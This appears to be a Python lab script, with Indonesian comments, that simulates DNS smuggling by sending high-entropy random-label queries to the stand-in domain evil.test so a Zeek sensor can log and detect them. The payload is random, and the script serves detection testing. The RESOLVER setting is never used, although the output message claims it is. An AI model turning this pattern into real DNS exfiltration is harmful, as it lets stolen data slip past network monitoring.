#!/usr/bin/env python3
"""Kartu: DNS smuggling — query DNS dengan label panjang/acak ke evil.test.

Owner: M6. Jalankan dari dalam lab (mis. container `staff`), arahkan resolver
ke DNS lab agar tercatat di dns.log Zeek.
"""
import os
import time

RESOLVER = os.environ.get("DNS_RESOLVER", "172.16.10.53")
DOMAIN = os.environ.get("SMUGGLE_DOMAIN", "evil.test")
COUNT = int(os.environ.get("SMUGGLE_COUNT", "30"))


def main():
    import socket
    for i in range(COUNT):
        label = os.urandom(30).hex()  # 60 char hex -> entropi tinggi
        name = f"{label}.{DOMAIN}"
        try:
            socket.gethostbyname(name)  # query; NXDOMAIN tidak masalah
        except OSError:
            pass
        time.sleep(2)
    print(f"[dns_smuggling] {COUNT} query ke {DOMAIN} via {RESOLVER}")


if __name__ == "__main__":
    main()
